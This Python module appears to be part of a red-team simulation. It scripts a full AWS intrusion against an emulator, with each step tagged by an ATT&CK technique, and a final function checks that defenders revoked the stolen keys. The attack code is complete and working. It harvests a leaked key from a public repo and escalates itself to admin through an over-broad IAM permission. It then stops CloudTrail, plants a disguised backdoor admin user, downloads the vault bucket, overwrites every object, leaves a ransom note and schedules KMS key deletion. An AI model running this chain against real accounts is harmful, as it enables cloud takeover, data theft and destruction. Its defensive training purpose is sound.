"""Loki: the trickster. A scripted, realistic AWS intrusion (red team).

In the myth, Loki can't harm Baldr himself, so he puts a mistletoe dart in the
hand of blind Höðr and guides his aim. Here, Loki can't reach Baldr's vault
himself, so he uses Höðr's leaked access key, and the "mistletoe" is one
over-broad permission on Höðr's hand-made user: iam:PutUserPolicy on "*".

Every step is a real AWS API call against the emulator, evaluated by IAM, and
recorded by Ratatoskr. Each step is labelled with its MITRE ATT&CK technique.
"""

from __future__ import annotations

import json
import os
from pathlib import Path

from botocore.exceptions import ClientError

from . import leaks, realm

BACKDOOR_USER = "svc-backup-sync"  # named to blend in
MISTLETOE = "mistletoe"
RANSOM_NOTE = "README-RESTORE-YOUR-FILES.txt"


def _try(fn) -> str:
    try:
        fn()
        return "ok"
    except ClientError as e:
        return e.response["Error"]["Code"]


def harvest(public_repo: Path) -> tuple[realm.Actor, dict]:
    """Loki's scraper: run a secret scanner over a public repository, exactly
    what bots do to every push on GitHub. Returns the stolen key as an actor."""
    found = []
    for f in leaks.files(public_repo):
        found += leaks.secrets_in(f.read_text(encoding="utf-8", errors="replace"))
    key_id = next(s for s in found if s.startswith("AKIA"))
    secret = next(s for s in found if len(s) == 40 and not s.startswith("AKIA"))
    report = leaks.scan(public_repo)
    return realm.Actor("hodr", key_id, secret, realm.IP_LOKI, realm.UA_LOKI), report


def attack(endpoint: str, hodr_key: realm.Actor, trail_name: str = realm.TRAIL_NAME,
           kms_key_id: str | None = None, bucket: str = realm.VAULT_BUCKET, leak: dict | None = None) -> dict:
    steps: list[dict] = []

    def step(technique: str, tactic: str, what: str, result: str):
        steps.append({"technique": technique, "tactic": tactic, "what": what, "result": result, "at": realm.iso()})

    as_hodr = lambda svc, region=realm.REGION: realm.client(svc, hodr_key, endpoint, region)  # noqa: E731

    # 0. Credential access: the key was committed to a public dotfiles repo.
    if leak:
        first = leak["leaks"][0]
        step("T1552.001", "Credential Access", f"Scraped Höðr's public dotfiles: {first['title']} {first['preview']} "
             f"in {first['file']}", f"{len(leak['leaks'])} secret(s) found")

    # 1. Initial access: is the key alive? (GetCallerIdentity needs no permission.)
    who = as_hodr("sts").get_caller_identity()["Arn"]
    step("T1078.004", "Initial Access", f"Logged in with Höðr's leaked access key from {realm.IP_LOKI} ({who})", "ok")

    # 2. Discovery: what can this key do? Several calls fail, which is noisy.
    probes = {
        "s3:ListBuckets": lambda: as_hodr("s3").list_buckets(),
        "iam:ListUsers": lambda: as_hodr("iam").list_users(),
        "iam:ListUserPolicies(hodr)": lambda: as_hodr("iam").list_user_policies(UserName="hodr"),
        "iam:GetUserPolicy(hodr)": lambda: as_hodr("iam").get_user_policy(UserName="hodr", PolicyName="legacy-ops"),
        "ec2:DescribeInstances": lambda: as_hodr("ec2").describe_instances(),
        "kms:ListKeys": lambda: as_hodr("kms").list_keys(),
        "cloudtrail:DescribeTrails": lambda: as_hodr("cloudtrail").describe_trails(),
        "ec2:DescribeInstances(us-east-1)": lambda: as_hodr("ec2", "us-east-1").describe_instances(),
        "s3:ListObjects(vault)": lambda: as_hodr("s3").list_objects_v2(Bucket=bucket),
    }
    results = {name: _try(fn) for name, fn in probes.items()}
    denied = [n for n, r in results.items() if r != "ok"]
    step("T1580", "Discovery", f"Enumerated {len(probes)} APIs; {len(denied)} denied ({', '.join(denied)})",
         "found the mistletoe: iam:PutUserPolicy on '*'")

    # 3. Privilege escalation: write himself an admin policy.
    as_hodr("iam").put_user_policy(UserName="hodr", PolicyName=MISTLETOE, PolicyDocument=json.dumps(
        {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}))
    step("T1098.003", "Privilege Escalation", f"Put inline policy '{MISTLETOE}' (Action * on *) on hodr", "now admin")

    # 4. Defense evasion: silence the account's audit trail.
    as_hodr("cloudtrail").stop_logging(Name=trail_name)
    step("T1562.008", "Defense Evasion", f"StopLogging on {trail_name}", "account trail stopped (Ratatoskr still records)")

    # 5. Persistence: a backdoor user with its own admin key.
    iam = as_hodr("iam")
    iam.create_user(UserName=BACKDOOR_USER)
    iam.attach_user_policy(UserName=BACKDOOR_USER, PolicyArn="arn:aws:iam::aws:policy/AdministratorAccess")
    k = iam.create_access_key(UserName=BACKDOOR_USER)["AccessKey"]
    backdoor = realm.Actor(BACKDOOR_USER, k["AccessKeyId"], k["SecretAccessKey"], realm.IP_LOKI, realm.UA_LOKI)
    step("T1136.003", "Persistence", f"Created user {BACKDOOR_USER} with AdministratorAccess and an access key", "backdoor ready")

    # 6. Collection / exfiltration with the backdoor key.
    s3 = realm.client("s3", backdoor, endpoint)
    keys = [o["Key"] for o in s3.list_objects_v2(Bucket=bucket).get("Contents", [])]
    stolen = 0
    for key in keys:
        s3.get_object(Bucket=bucket, Key=key)["Body"].read()
        stolen += 1
    step("T1530", "Collection", f"Downloaded {stolen} objects from {bucket}", f"{stolen} customer records stolen")

    # 7. Impact: "encrypt" every object in place, leave a note, and try to make
    #    recovery impossible by scheduling deletion of the KMS key.
    for key in keys:
        s3.put_object(Bucket=bucket, Key=key, Body=b"LOKI-ENCRYPTED:" + os.urandom(64))
    s3.put_object(Bucket=bucket, Key=RANSOM_NOTE, Body=b"Your files are encrypted. Pay 5 BTC to get them back. - L")
    step("T1486", "Impact", f"Overwrote {len(keys)} objects with ciphertext and left {RANSOM_NOTE}", "vault encrypted")
    if kms_key_id:
        realm.client("kms", backdoor, endpoint).schedule_key_deletion(KeyId=kms_key_id, PendingWindowInDays=7)
        step("T1485", "Impact", "ScheduleKeyDeletion on the vault's KMS key (7 days)", "key pending deletion")

    return {
        "attacker_ip": realm.IP_LOKI,
        "steps": steps,
        "objects_touched": keys,
        "credentials": [
            {"user": "hodr", "access_key": hodr_key.access_key, "secret": hodr_key.secret_key},
            {"user": BACKDOOR_USER, "access_key": backdoor.access_key, "secret": backdoor.secret_key},
        ],
    }


def retry(endpoint: str, credentials: list[dict], bucket: str = realm.VAULT_BUCKET) -> list[dict]:
    """After Thor acts, Loki tries every key he has again. All must be denied."""
    out = []
    for c in credentials:
        actor = realm.Actor(c["user"], c["access_key"], c["secret"], realm.IP_LOKI, realm.UA_LOKI)
        s3, iam = realm.client("s3", actor, endpoint), realm.client("iam", actor, endpoint)
        calls = {
            "s3:ListObjects(vault)": lambda s3=s3: s3.list_objects_v2(Bucket=bucket),
            "iam:CreateAccessKey": lambda iam=iam, user=actor.name: iam.create_access_key(UserName=user),
        }
        for name, fn in calls.items():
            out.append({"user": c["user"], "access_key": c["access_key"], "call": name, "result": _try(fn)})
    return out
